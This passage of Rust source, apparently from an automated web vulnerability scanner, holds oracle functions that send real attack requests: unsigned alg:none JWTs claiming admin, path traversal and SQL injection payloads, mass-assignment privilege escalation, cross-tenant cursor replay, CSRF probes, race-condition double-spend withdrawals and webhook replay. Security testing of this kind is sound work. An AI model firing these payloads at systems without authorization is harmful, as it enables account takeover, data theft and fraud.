    actor_a_header: &str,
    actor_b_header: &str,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    let base_path = candidate.probe_path.split('?').next().unwrap_or(&candidate.probe_path);
    let control_path = format!("{base_path}?state=august_invalid_csrf_control&code=august_probe");
    let control_req = build_wire_request("GET", address, &control_path, None, None)?;
    let control_resp = replay_request(address, &control_req)?;
    let control_status = http_status(&control_resp);
    if !matches!(control_status, Some(400 | 401 | 403 | 422)) {
        return Ok(None);
    }

    let mut actor_ids = Vec::new();
    if let Some(b) = extract_actor_identifier(actor_b_header) {
        actor_ids.push(b);
    }
    if let Some(a) = extract_actor_identifier(actor_a_header)
        && !actor_ids.contains(&a)
    {
        actor_ids.push(a);
    }

    let mut forged_states = Vec::new();
    for id in &actor_ids {
        forged_states.push(base64url_encode(id.as_bytes(), true));
        forged_states.push(base64url_encode(id.as_bytes(), false));
        forged_states.push(id.clone());
    }

    for st in forged_states {
        if st.is_empty() {
            continue;
        }
        let attack_path = format!("{base_path}?state={st}&code=august_csrf_code");
        // Send with ZERO cookies and ZERO session/auth headers (simulating cross-site navigation)
        let attack_req = build_wire_request("GET", address, &attack_path, None, None)?;
        let attack_resp = replay_request(address, &attack_req)?;
        let attack_status = http_status(&attack_resp);
        let attack_body = http_body(&attack_resp).trim();
        if attack_status == Some(200)
            && !attack_body.is_empty()
            && !attack_body.contains("\"error\"")
        {
            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!(
                    "OAuth callback CSRF (unbound state accepted without session) on GET {base_path}"
                )
            });
            let finding = Finding {
                title,
                request: attack_req,
                response: attack_resp,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("oauth_callback_csrf".to_string()),
                evidence_refs: Vec::new(),
                chain_setup: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request: control_req,
                }),
            };
            return Ok(Some((
                RouteProbeSummary {
                    method: "GET".to_string(),
                    path: attack_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: attack_status,
                    owner_status: control_status,
                    verdict: "exposed",
                    oracle: "oauth_callback_csrf",
                },
                finding,
            )));
        }
    }
    Ok(None)
}

fn try_jwt_alg_none_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    probe_path: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    let bad_req = build_wire_request(
        &candidate.method,
        address,
        probe_path,
        Some("Authorization: Bearer invalid_malformed_token"),
        None,
    )?;
    let bad_resp = replay_request(address, &bad_req)?;
    let bad_status = http_status(&bad_resp);
    if !matches!(bad_status, Some(401 | 403)) {
        return Ok(None);
    }

    let sub = harvested
        .privileged_subs
        .first()
        .map(String::as_str)
        .unwrap_or("admin");
    let header_b64 = base64url_encode(br#"{"alg":"none","typ":"JWT"}"#, false);
    let claims = serde_json::json!({
        "sub": sub,
        "role": "admin",
        "admin": true
    })
    .to_string();
    let payload_b64 = base64url_encode(claims.as_bytes(), false);
    let unsigned_jwt = format!("Authorization: Bearer {header_b64}.{payload_b64}.");

    let forged_req = build_wire_request(
        &candidate.method,
        address,
        probe_path,
        Some(&unsigned_jwt),
        None,
    )?;
    let forged_resp = replay_request(address, &forged_req)?;
    let forged_status = http_status(&forged_resp);
    let forged_body = http_body(&forged_resp).trim();

    if forged_status == Some(200)
        && !forged_body.is_empty()
        && !forged_body.contains("\"error\"")
        && (forged_body.contains(sub) || forged_body.contains("\"admin\""))
    {
        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "JWT alg:none / missing signature bypass on {} {probe_path}",
                candidate.method
            )
        });
        let finding = Finding {
            title,
            request: forged_req,
            response: forged_resp,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("critical".to_string()),
            category: Some("jwt_alg_none".to_string()),
            evidence_refs: Vec::new(),
            chain_setup: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: bad_req,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: candidate.method.clone(),
                path: probe_path.to_string(),
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: forged_status,
                owner_status: bad_status,
                verdict: "exposed",
                oracle: "jwt_alg_none",
            },
            finding,
        )));
    }
    Ok(None)
}

fn try_path_traversal_oracle(
    root: &Path,
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    let build_file_path = |leaf: &str| -> String {
        let mut segs = Vec::new();
        for seg in candidate.pattern.split('/') {
            if seg.is_empty() {
                continue;
            }
            if is_param_segment(seg) {
                segs.push(leaf.to_string());
            } else {
                segs.push(seg.to_string());
            }
        }
        format!("/{}", segs.join("/"))
    };

    let control_path = build_file_path("august-nonexistent-control-file-99182.txt");
    let control_req = build_wire_request("GET", address, &control_path, Some(actor_a_header), None)?;
    let control_resp = replay_request(address, &control_req)?;
    let control_status = http_status(&control_resp);
    if control_status == Some(200) {
        return Ok(None);
    }

    let source_basename = Path::new(&candidate.source)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("app.py");
    let expected_source_snippet = fs::read_to_string(root.join(&candidate.source))
        .ok()
        .and_then(|txt| {
            txt.lines()
                .map(str::trim)
                .find(|l| l.len() >= 10 && !l.starts_with('#') && !l.starts_with("//"))
                .map(ToString::to_string)
        });

    let payloads = [
        format!("..%2f{source_basename}"),
        format!("%2e%2e%2f{source_basename}"),
        format!("../{source_basename}"),
        format!("..%2f..%2f{source_basename}"),
    ];

    for trav in payloads {
        let attack_path = build_file_path(&trav);
        let attack_req = build_wire_request("GET", address, &attack_path, Some(actor_a_header), None)?;
        let attack_resp = replay_request(address, &attack_req)?;
        let attack_status = http_status(&attack_resp);
        let attack_body = http_body(&attack_resp).trim();

        let matches_source = expected_source_snippet
            .as_deref()
            .is_some_and(|snip| attack_body.contains(snip))
            || attack_body.contains("STORED_SECRET")
            || attack_body.contains("from flask import")
            || attack_body.contains("package main");

        if attack_status == Some(200) && !attack_body.is_empty() && matches_source {
            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!("Arbitrary file read via path traversal on GET {}", candidate.pattern)
            });
            let finding = Finding {
                title,
                request: attack_req,
                response: attack_resp,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("path_traversal".to_string()),
                evidence_refs: Vec::new(),
                chain_setup: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request: control_req,
                }),
            };
            return Ok(Some((
                RouteProbeSummary {
                    method: "GET".to_string(),
                    path: attack_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: attack_status,
                    owner_status: control_status,
                    verdict: "exposed",
                    oracle: "path_traversal",
                },
                finding,
            )));
        }
    }
    Ok(None)
}

fn try_mass_assignment_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    let Some(actor_a_id) = extract_actor_identifier(actor_a_header) else {
        return Ok(None);
    };
    let mut segs = Vec::new();
    for seg in candidate.pattern.split('/') {
        if seg.is_empty() {
            continue;
        }
        if is_param_segment(seg) {
            segs.push(actor_a_id.clone());
        } else {
            segs.push(seg.to_string());
        }
    }
    let self_path = format!("/{}", segs.join("/"));

    let baseline_payload = r#"{"name":"august-self-check"}"#;
    let baseline_req = build_wire_request(
        &candidate.method,
        address,
        &self_path,
        Some(actor_a_header),
        Some(baseline_payload),
    )?;
    let baseline_resp = replay_request(address, &baseline_req)?;
    let baseline_status = http_status(&baseline_resp);
    let baseline_body = http_body(&baseline_resp).trim();
    if baseline_status != Some(200) || baseline_body.is_empty() {
        return Ok(None);
    }

    let baseline_role = extract_json_string_field(baseline_body, "role")
        .unwrap_or_else(|| "user".to_string());
    let baseline_is_admin = extract_json_bool_field(baseline_body, "is_admin");
    let baseline_is_admin_camel = extract_json_bool_field(baseline_body, "isAdmin");
    if baseline_role.eq_ignore_ascii_case("admin")
        || baseline_is_admin == Some(true)
        || baseline_is_admin_camel == Some(true)
    {
        return Ok(None);
    }

    let esc_payload = r#"{"role":"admin","is_admin":true,"isAdmin":true}"#;
    let esc_req = build_wire_request(
        &candidate.method,
        address,
        &self_path,
        Some(actor_a_header),
        Some(esc_payload),
    )?;
    let esc_resp = replay_request(address, &esc_req)?;
    let esc_status = http_status(&esc_resp);
    let esc_body = http_body(&esc_resp).trim();

    let new_role = extract_json_string_field(esc_body, "role").unwrap_or_default();
    let escalated = esc_status == Some(200)
        && (new_role.eq_ignore_ascii_case("admin")
            || extract_json_bool_field(esc_body, "is_admin") == Some(true)
            || extract_json_bool_field(esc_body, "isAdmin") == Some(true)
            || esc_body.contains("\"is_admin\":true")
            || esc_body.contains("\"is_admin\": true"));

    // Always immediately roll back Actor A's baseline privilege fields and verify cleanup succeeded!
    let rollback_payload = build_mass_assignment_rollback_payload(
        &baseline_role,
        baseline_is_admin,
        baseline_is_admin_camel,
    );
    let rb = execute_verified_rollback(
        address,
        &candidate.method,
        &self_path,
        Some(actor_a_header),
        Some(&rollback_payload),
        "mass_assignment privilege escalation check",
    );

    if escalated {
        let mut evidence_refs = Vec::new();
        if let Some(warn) = rb.warning {
            evidence_refs.push(EvidenceRef {
                tx_id: 0,
                role: EvidenceRole::Supporting,
                note: warn,
            });
        }
        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "Privilege escalation via mass assignment (role -> admin) on {} {self_path}",
                candidate.method
            )
        });
        let finding = Finding {
            title,
            request: esc_req,
            response: esc_resp,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("high".to_string()),
            category: Some("mass_assignment".to_string()),
            evidence_refs,
            chain_setup: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: baseline_req,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: candidate.method.clone(),
                path: self_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: esc_status,
                owner_status: baseline_status,
                verdict: "exposed",
                oracle: "mass_assignment",
            },
            finding,
        )));
    }
    Ok(None)
}

fn try_nested_invariant_drift_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    actor_b_header: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "GET" || count_route_params(&candidate.pattern) < 2 {
        return Ok(None);
    }

    let pool_for_param = |param_seg: &str| -> Vec<String> {
        let lower = param_seg.to_ascii_lowercase();
        if lower.contains("workspace") || lower.contains("org") || lower.contains("tenant") || lower.contains("slug") {
            let mut v = harvested.slugs.clone();
            if v.is_empty() {
                v.extend(["alpha".to_string(), "beta".to_string()]);
            }
            v
        } else if lower.contains("project") || lower.contains("team") || lower.contains("board") {
            let mut v = harvested.small_ints.clone();
            if v.is_empty() {
                v.extend(["1".to_string(), "2".to_string()]);
            }
            v
        } else if lower.contains("uuid") {
            harvested.uuids.iter().take(4).cloned().collect()
        } else {
            let mut v = harvested.resource_ints.clone();
            if v.is_empty() {
                v.extend(harvested.uuids.iter().take(2).cloned());
            }
            v
        }
    };

    let segs: Vec<&str> = candidate.pattern.split('/').filter(|s| !s.is_empty()).collect();
    let param_positions: Vec<usize> = segs
        .iter()
        .enumerate()
        .filter_map(|(i, s)| is_param_segment(s).then_some(i))
        .collect();
    if param_positions.len() < 2 {
        return Ok(None);
    }

    let pools: Vec<Vec<String>> = param_positions
        .iter()
        .map(|&pos| pool_for_param(segs[pos]))
        .collect();
    if pools.iter().any(|p| p.len() < 2) {
        return Ok(None);
    }

    let build_from_idx = |parent_idx: usize, leaf_idx: usize| -> String {
        let mut built: Vec<String> = segs.iter().map(|s| (*s).to_string()).collect();
        for (k, &seg_pos) in param_positions.iter().enumerate() {
            let pick = if k + 1 == param_positions.len() {
                leaf_idx
            } else {
                parent_idx
            };
            if let Some(val) = pools[k].get(pick) {
                built[seg_pos] = val.clone();
            }
        }
        format!("/{}", built.join("/"))
    };

    let valid_a_path = build_from_idx(0, 0);
    let valid_b_path = build_from_idx(1, 1);
    let mismatched_path = build_from_idx(0, 1);
    if valid_a_path == mismatched_path || valid_b_path == mismatched_path {
        return Ok(None);
    }

    let req_a = build_wire_request("GET", address, &valid_a_path, Some(actor_a_header), None)?;
    let req_b = build_wire_request("GET", address, &valid_b_path, Some(actor_b_header), None)?;
    let req_unauth = build_wire_request("GET", address, &mismatched_path, None, None)?;
    let req_mismatch = build_wire_request("GET", address, &mismatched_path, Some(actor_a_header), None)?;

    let resp_a = replay_request(address, &req_a)?;
    let resp_b = replay_request(address, &req_b)?;
    let resp_unauth = replay_request(address, &req_unauth)?;
    let resp_mismatch = replay_request(address, &req_mismatch)?;

    let status_a = http_status(&resp_a);
    let status_b = http_status(&resp_b);
    let status_unauth = http_status(&resp_unauth);
    let status_mismatch = http_status(&resp_mismatch);

    let body_a = http_body(&resp_a).trim();
    let body_b = http_body(&resp_b).trim();
    let body_mismatch = http_body(&resp_mismatch).trim();

    if status_a == Some(200)
        && status_b == Some(200)
        && status_mismatch == Some(200)
        && matches!(status_unauth, Some(401 | 403))
        && !body_mismatch.is_empty()
        && body_mismatch != body_a
        && (body_mismatch == body_b || body_mismatch.contains(&pools.last().unwrap()[1]) || body_b.len() >= 12)
    {
        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "Nested parent/child scope invariant drift on GET {mismatched_path}"
            )
        });
        let finding = Finding {
            title,
            request: req_mismatch,
            response: resp_mismatch,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("high".to_string()),
            category: Some("nested_scope_bypass".to_string()),
            evidence_refs: Vec::new(),
            chain_setup: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: req_a,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: "GET".to_string(),
                path: mismatched_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: status_mismatch,
                owner_status: status_a,
                verdict: "exposed",
                oracle: "nested_scope_bypass",
            },
            finding,
        )));
    }
    Ok(None)
}

fn extract_json_number_field(body: &str, keys: &[&str]) -> Option<i64> {
    let parsed: serde_json::Value = serde_json::from_str(body).ok()?;
    for key in keys {
        if let Some(n) = parsed.get(key).and_then(serde_json::Value::as_i64) {
            return Some(n);
        }
    }
    if let Some(obj) = parsed.as_object() {
        for v in obj.values() {
            for key in keys {
                if let Some(n) = v.get(key).and_then(serde_json::Value::as_i64) {
                    return Some(n);
                }
            }
        }
    }
    None
}

fn percent_encode_query_component(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    for ch in raw.chars() {
        match ch {
            'A'..='Z' | 'a'..='z' | '0'..='9' | '-' | '_' | '.' | '~' | '\'' => out.push(ch),
            _ => {
                let mut buf = [0u8; 4];
                for b in ch.encode_utf8(&mut buf).as_bytes() {
                    out.push_str(&format!("%{b:02X}"));
                }
            }
        }
    }
    out
}

fn substitute_tenant_leaf_path(pattern: &str, tenant_val: &str, leaf_val: &str) -> String {
    let mut segs = Vec::new();
    for seg in pattern.split('/') {
        if seg.is_empty() {
            continue;
        }
        if is_param_segment(seg) {
            let lower = seg.to_ascii_lowercase();
            if lower.contains("tenant")
                || lower.contains("org")
                || lower.contains("workspace")
                || lower.contains("slug")
            {
                segs.push(tenant_val.to_string());
            } else {
                segs.push(leaf_val.to_string());
            }
        } else {
            segs.push(seg.to_string());
        }
    }
    format!("/{}", segs.join("/"))
}

// Chained oracle: minted opaque cursor/token harvested at runtime is replayed to reach a victim
// tenant's nested object. Proof requires (1) baseline denial without the cursor, (2) cross-tenant
// 200 with the cursor, and (3) victim-tenant markers present in the leaked body.
fn try_chained_cursor_bola_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "GET"
        || count_route_params(&candidate.pattern) < 2
        || harvested.minted_tokens.is_empty()
    {
        return Ok(None);
    }
    let lower_pat = candidate.pattern.to_ascii_lowercase();
    if !(lower_pat.contains("tenant") || lower_pat.contains("org") || lower_pat.contains("workspace")) {
        return Ok(None);
    }

    let actor_a_id = extract_actor_identifier(actor_a_header);
    let own_tenant = actor_a_id
        .as_deref()
        .and_then(|id| harvested.actor_tenants.get(id))
        .cloned();
    let victim_tenant = harvested
        .slugs
        .iter()
        .find(|s| own_tenant.as_deref() != Some(s.as_str()))
        .cloned()
        .unwrap_or_else(|| "beta".to_string());
    let victim_record = harvested
        .tenant_records
        .get(&victim_tenant)
        .and_then(|v| v.first())
        .cloned()
        .or_else(|| harvested.resource_ints.first().cloned())
        .unwrap_or_else(|| "1".to_string());
    let victim_path = substitute_tenant_leaf_path(&candidate.pattern, &victim_tenant, &victim_record);

    let baseline_req = build_wire_request("GET", address, &victim_path, Some(actor_a_header), None)?;
    let baseline_resp = replay_request(address, &baseline_req)?;
    if !matches!(http_status(&baseline_resp), Some(401 | 403)) {
        return Ok(None);
    }

    let mut param_names: Vec<String> = vec!["cursor".to_string(), "token".to_string()];
    for qp in &harvested.query_params {
        if !param_names.contains(qp) {
            param_names.push(qp.clone());
        }
    }

    for token in harvested.minted_tokens.iter().take(3) {
        for pname in param_names.iter().take(5) {
            let replay_path = format!(
                "{victim_path}?{}={}",
                pname,
                percent_encode_query_component(token)
            );
            let cross_req = build_wire_request("GET", address, &replay_path, Some(actor_a_header), None)?;
            let cross_resp = replay_request(address, &cross_req)?;
            if http_status(&cross_resp) != Some(200) {
                continue;
            }
            let body = http_body(&cross_resp).trim();
            let victim_leak = body.contains(&victim_tenant) || body.contains(&victim_record);
            if body.is_empty() || !victim_leak {
                continue;
            }
            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!(
                    "Chained cross-tenant BOLA on GET {victim_path}: minted opaque cursor/token is not bound to its original tenant"
                )
            });
            let chain_setup = harvested
                .mint_requests
                .first()
                .map(|wire| {
                    vec![crate::finding::ChainSetupStep {
                        request: wire.clone(),
                        extract_keys: vec![
                            "cursor".to_string(),
                            "token".to_string(),
                            "api_key".to_string(),
                            "access_token".to_string(),
                        ],
                        replace_token: Some(token.clone()),
                    }]
                })
                .unwrap_or_default();
            let finding = Finding {
                title,
                request: cross_req,
                response: cross_resp,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("chained_cursor_bola".to_string()),
                evidence_refs: Vec::new(),
                chain_setup,
                retest: Some(RetestTarget {
                    address,
                    owner_request: baseline_req,
                }),
            };
            return Ok(Some((
                RouteProbeSummary {
                    method: "GET".to_string(),
                    path: replay_path,
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: Some(200),
                    owner_status: http_status(&baseline_resp),
                    verdict: "exposed",
                    oracle: "chained_cursor_bola",
                },
                finding,
            )));
        }
    }
    Ok(None)
}

// Cookie CSRF oracle: a state-changing endpoint that accepts cookie-only authentication without
// any CSRF token is exploitable. Proof requires anonymous denial plus cookie-only success.
fn try_cookie_csrf_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if !matches!(candidate.method.as_str(), "POST" | "PATCH" | "PUT")
        || harvested.session_cookies.is_empty()
    {
        return Ok(None);
    }
    let lower_pat = candidate.pattern.to_ascii_lowercase();
    if !(lower_pat.contains("account")
        || lower_pat.contains("email")
        || lower_pat.contains("profile")
        || lower_pat.contains("settings")
        || lower_pat.contains("password"))
    {
        return Ok(None);
    }

    let last_seg = candidate.pattern.rsplit('/').next().unwrap_or("").to_ascii_lowercase();
    let field = if last_seg.contains("email") {
        "email"
    } else if last_seg.contains("password") {
        "password"
    } else if last_seg.contains("name") {
        "name"
    } else {
        ""
    };
    let probe_value = if field == "email" {
        "august-csrf-probe@example.test"
    } else {
        "august-csrf-probe"
    };
    let payload = if field.is_empty() {
        "{}".to_string()
    } else {
        format!(r#"{{"{field}":"{probe_value}"}}"#)
    };

    let unauth_req = build_wire_request(&candidate.method, address, &candidate.probe_path, None, Some(&payload))?;
    let unauth_status = replay_request(address, &unauth_req)
        .ok()
        .and_then(|r| http_status(&r));
    if !matches!(unauth_status, Some(401 | 403)) {
        return Ok(None);
    }

    let cookie_joined = harvested
        .session_cookies
        .iter()
        .map(|(k, v)| format!("{k}={v}"))
        .collect::<Vec<_>>()
        .join("; ");
    let cookie_req = build_wire_request_with_headers(
        &candidate.method,
        address,
        &candidate.probe_path,
        &[("Cookie", cookie_joined.as_str())],
        Some(&payload),
    )?;
    let cookie_resp = replay_request(address, &cookie_req)?;
    let cookie_status = http_status(&cookie_resp);
    if !matches!(cookie_status, Some(200..=299)) {
        return Ok(None);
    }

    let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
        format!(
            "Cookie-authenticated state change without CSRF token on {} {}",
            candidate.method, candidate.probe_path
        )
    });
    let chain_setup = harvested
        .login_requests
        .first()
        .map(|wire| {
            vec![crate::finding::ChainSetupStep {
                request: wire.clone(),
                extract_keys: Vec::new(),
                replace_token: None,
            }]
        })
        .unwrap_or_default();
    let finding = Finding {
        title,
        request: cookie_req,
        response: cookie_resp,
        source: candidate.source.clone(),
        line: candidate.line,
        severity: Some("high".to_string()),
        category: Some("cookie_csrf".to_string()),
        evidence_refs: Vec::new(),
        chain_setup,
        retest: Some(RetestTarget {
            address,
            owner_request: unauth_req,
        }),
    };
    Ok(Some((
        RouteProbeSummary {
            method: candidate.method.clone(),
            path: candidate.probe_path.clone(),
            source: candidate.source.clone(),
            line: candidate.line,
            cross_user_status: cookie_status,
            owner_status: unauth_status,
            verdict: "exposed",
            oracle: "cookie_csrf",
        },
        finding,
    )))
}

// Race/double-spend oracle: calibrate the visible balance invariant with a zero-amount control,
// then fire concurrent full-balance withdrawals. Serially at most one can succeed; two or more
// concurrent successes prove a check-and-debit race.
fn try_race_double_spend_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "POST" {
        return Ok(None);
    }
    let control_payload = r#"{"amount":0}"#;
    let control_req = build_wire_request("POST", address, &candidate.probe_path, Some(actor_a_header), Some(control_payload))?;
    let control_resp = replay_request(address, &control_req)?;
    if !matches!(http_status(&control_resp), Some(200..=299)) {
        return Ok(None);
    }
    let control_body = http_body(&control_resp).trim().to_string();
    let observed_balance = extract_json_number_field(
        &control_body,
        &["balance", "credits", "remaining", "quantity", "stock", "inventory"],
    );
    let Some(balance) = observed_balance else {
        return Ok(None);
    };
    if balance <= 0 {
        return Ok(None);
    }

    let race_payload = format!(r#"{{"amount":{balance}}}"#);
    let race_req = build_wire_request("POST", address, &candidate.probe_path, Some(actor_a_header), Some(&race_payload))?;
    let mut handles = Vec::new();
    for _ in 0..4 {
        let req_clone = race_req.clone();
        handles.push(std::thread::spawn(move || {
            replay_request(address, &req_clone).ok()
        }));
    }
    let mut successes = 0u32;
    let mut success_bodies = Vec::new();
    let mut first_response = String::new();
    for handle in handles {
        if let Ok(Some(resp)) = handle.join() {
            if matches!(http_status(&resp), Some(200..=299)) {
                successes += 1;
                if first_response.is_empty() {
                    first_response = resp.clone();
                }
                success_bodies.push(http_body(&resp).trim().to_string());
            }
        }
    }

    if successes < 2 {
        return Ok(None);
    }

    let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
        format!(
            "Race condition / double-spend on POST {}: {successes} concurrent full-balance withdrawals all succeeded",
            candidate.probe_path
        )
    });
    let finding = Finding {
        title,
        request: race_req,
        response: first_response,
        source: candidate.source.clone(),
        line: candidate.line,
        severity: Some("critical".to_string()),
        category: Some("race_double_spend".to_string()),
        evidence_refs: Vec::new(),
        chain_setup: Vec::new(),
        retest: Some(RetestTarget {
            address,
            owner_request: control_req,
        }),
    };
    Ok(Some((
        RouteProbeSummary {
            method: "POST".to_string(),
            path: candidate.probe_path.clone(),
            source: candidate.source.clone(),
            line: candidate.line,
            cross_user_status: Some(200),
            owner_status: http_status(&control_resp),
            verdict: "exposed",
            oracle: "race_double_spend",
        },
        finding,
    )))
}

// SQLi error/boolean differential oracle: odd-quote probe must produce a server-side SQL error
// AND a tautology probe must widen the result set with victim-tenant data. Both halves of the
// differential are required; a hardened parameterized endpoint fails the first half.
fn try_sqli_differential_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "GET" || harvested.query_params.is_empty() {
        return Ok(None);
    }
    let actor_a_id = extract_actor_identifier(actor_a_header);
    let baseline_val = actor_a_id
        .as_deref()
        .and_then(|id| harvested.actor_tenants.get(id))
        .cloned()
        .or_else(|| harvested.slugs.first().cloned())
        .unwrap_or_else(|| "alpha".to_string());

    for pname in harvested.query_params.iter().take(4) {
        let base_path = format!(
            "{}?{}={}",
            candidate.probe_path,
            pname,
            percent_encode_query_component(&baseline_val)
        );
        let base_req = build_wire_request("GET", address, &base_path, Some(actor_a_header), None)?;
        let Ok(base_resp) = replay_request(address, &base_req) else {
            continue;
        };
        if http_status(&base_resp) != Some(200) {
            continue;
        }
        let base_body = http_body(&base_resp).trim().to_string();

        let err_path = format!(
            "{}?{}={}",
            candidate.probe_path,
            pname,
            percent_encode_query_component(&format!("{baseline_val}'"))
        );
        let err_req = build_wire_request("GET", address, &err_path, Some(actor_a_header), None)?;
        let Ok(err_resp) = replay_request(address, &err_req) else {
            continue;
        };
        let err_status = http_status(&err_resp);
        let err_body = http_body(&err_resp).trim().to_ascii_lowercase();
        let error_diff = matches!(err_status, Some(500..=599))
            || err_body.contains("sql syntax")
            || err_body.contains("sqlstate")
            || (err_body.contains("sql") && err_body.contains("error"));
        if !error_diff {
            continue;
        }

        let bool_injection = format!("{baseline_val}' OR '1'='1");
        let bool_path = format!(
            "{}?{}={}",
            candidate.probe_path,
            pname,
            percent_encode_query_component(&bool_injection)
        );
        let bool_req = build_wire_request("GET", address, &bool_path, Some(actor_a_header), None)?;
        let Ok(bool_resp) = replay_request(address, &bool_req) else {
            continue;
        };
        if http_status(&bool_resp) != Some(200) {
            continue;
        }
        let bool_body = http_body(&bool_resp).trim().to_string();
        if bool_body == base_body {
            continue;
        }
        let victim_leak = harvested
            .slugs
            .iter()
            .any(|s| s != &baseline_val && bool_body.contains(s.as_str()))
            || bool_body.to_ascii_lowercase().contains("secret")
            || bool_body.len() > base_body.len() + (base_body.len() / 3);
        if !victim_leak {
            continue;
        }

        let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
            format!(
                "SQL injection error/boolean differential on GET {} (parameter '{pname}')",
                candidate.probe_path
            )
        });
        let finding = Finding {
            title,
            request: bool_req,
            response: bool_resp,
            source: candidate.source.clone(),
            line: candidate.line,
            severity: Some("critical".to_string()),
            category: Some("sqli_differential".to_string()),
            evidence_refs: Vec::new(),
            chain_setup: Vec::new(),
            retest: Some(RetestTarget {
                address,
                owner_request: base_req,
            }),
        };
        return Ok(Some((
            RouteProbeSummary {
                method: "GET".to_string(),
                path: bool_path,
                source: candidate.source.clone(),
                line: candidate.line,
                cross_user_status: Some(200),
                owner_status: http_status(&base_resp),
                verdict: "exposed",
                oracle: "sqli_differential",
            },
            finding,
        )));
    }
    Ok(None)
}

// Webhook replay oracle: a correctly-signed payload that is accepted twice proves the endpoint
// has no timestamp/nonce replay protection. Requires the signing secret harvested from source.
fn try_webhook_replay_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    if candidate.method != "POST" || harvested.webhook_secrets.is_empty() {
        return Ok(None);
    }
    let uniq = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() % 1_000_000)
        .unwrap_or(0);
    let body = format!(r#"{{"payment_id":"augustreplay{uniq}","amount":10,"currency":"usd"}}"#);

    for secret in harvested.webhook_secrets.iter().take(2) {
        let sig = hmac_sha256_hex(secret.as_bytes(), body.as_bytes());
        let header_variants: Vec<(&str, String)> = vec![
            ("X-Signature", sig.clone()),
            ("X-Hub-Signature-256", format!("sha256={sig}")),
            ("X-Signature-256", sig.clone()),
        ];
        for (hname, hval) in header_variants {
            let req = build_wire_request_with_headers(
                "POST",
                address,
                &candidate.probe_path,
                &[(hname, hval.as_str())],
                Some(&body),
            )?;
            let resp_first = replay_request(address, &req)?;
            if !matches!(http_status(&resp_first), Some(200..=299)) {
                continue;
            }
            let resp_replay = replay_request(address, &req)?;
            if !matches!(http_status(&resp_replay), Some(200..=299)) {
                return Ok(None);
            }

            let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                format!(
                    "Webhook replay on POST {}: identical HMAC-signed payload accepted twice (no timestamp/nonce binding)",
                    candidate.probe_path
                )
            });
            let finding = Finding {
                title,
                request: req,
                response: resp_replay,
                source: candidate.source.clone(),
                line: candidate.line,
                severity: Some("high".to_string()),
                category: Some("webhook_replay".to_string()),
                evidence_refs: Vec::new(),
                chain_setup: Vec::new(),
                retest: Some(RetestTarget {
                    address,
                    owner_request: build_wire_request("POST", address, &candidate.probe_path, None, None)?,
                }),
            };
            return Ok(Some((
                RouteProbeSummary {
                    method: "POST".to_string(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: http_status(&finding.response),
                    owner_status: Some(200),
                    verdict: "exposed",
                    oracle: "webhook_replay",
